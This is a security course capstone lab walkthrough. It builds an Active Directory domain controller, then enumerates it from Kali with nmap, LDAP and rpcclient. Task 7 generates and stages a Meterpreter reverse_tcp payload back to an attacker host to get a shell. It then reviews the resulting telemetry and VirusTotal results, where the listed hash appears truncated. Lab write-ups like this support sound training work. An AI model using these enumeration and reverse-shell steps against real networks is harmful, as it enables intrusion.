# Capstone Lab Walkthrough

## Task 1: AD DS & DNS Installation
* Installed **Active Directory Domain Services** and **DNS Server** via Server Manager on Windows Server 2022 (`WIN-5AH7UHI1GAB`).
* Promoted the server to a Domain Controller and created a new forest (`domain.com`).

## Task 2: Controlled Insider User Creation
* Created low-privilege domain user `johnson` under `domain.com/Users` for authenticated enumeration and AD Explorer testing.

## Task 3: SMB Shared Folder Setup
* Created and shared `C:\shared` via Advanced Sharing to evaluate SMB exposure and access boundaries.

## Task 4–5: Network & Service Enumeration (Kali Linux)
* Verified connectivity to `192.168.75.144`.
* Ran `nmap`, `nmap -sV`, `nmap -p 445 --script smb-protocols`, and `nmap -p 445 --script smb-os-discovery`.
* Identified core AD/DC ports: `53`, `88`, `135`, `139`, `389`, `445`, `464`, `593`, `636`, `3268`, `3269`, `5985`, `8080`.

## Task 6: AD, LDAP & RPC Enumeration
* Queried LDAP Root DSE on port `389` (`DC=domain,DC=com`, LDAPv3, Global Catalog ready).
* Connected via `rpcclient -U 'domain.com/johnson' 192.168.75.144` and executed `enumdomusers`, `enumdomgroups`, and `getdompwinfo`.

## Task 7: Controlled Meterpreter Validation (Lab Only)
* Generated `windows/x64/meterpreter/reverse_tcp` targeting `LHOST=192.168.75.135`, `LPORT=4444`.
* Staged over `python3 -m http.server` (port `8000`), caught with `exploit/multi/handler`, and validated session telemetry (`getuid`, `sysinfo`, `shell`, `whoami`).

## Task 8: Active Directory Explorer Inspection
* Connected as `DOMAIN\johnson` to `WIN-5AH7UHI1GAB.domain.com` and inspected `CN=Users`, `CN=johnson`, `CN=Domain Admins`, `CN=Domain Users`, and `CN=Schema`.

## Task 9: Endpoint Telemetry & AI Correlation
* Collected `psinfo64.exe`, `psloggedon64.exe`, and `pslist64.exe` snapshots into `C:\Users\Public`.
* Correlated findings using AI triage (flagged `payload` / PID `5228`, multiple PowerShell/cmd shells, active `DOMAIN\Administrator` session, Firefox processes, and minor uptime discrepancy).

## Task 10: Static & Graph Analysis (VirusTotal)
* Reviewed `payload.exe` (`c6350e1a6903fd0199c2e9ff138f0ac294090026fd5aeb9f3a032f677bd9f`, 45/71 detections), PE sections, and Relations graph/tree view.
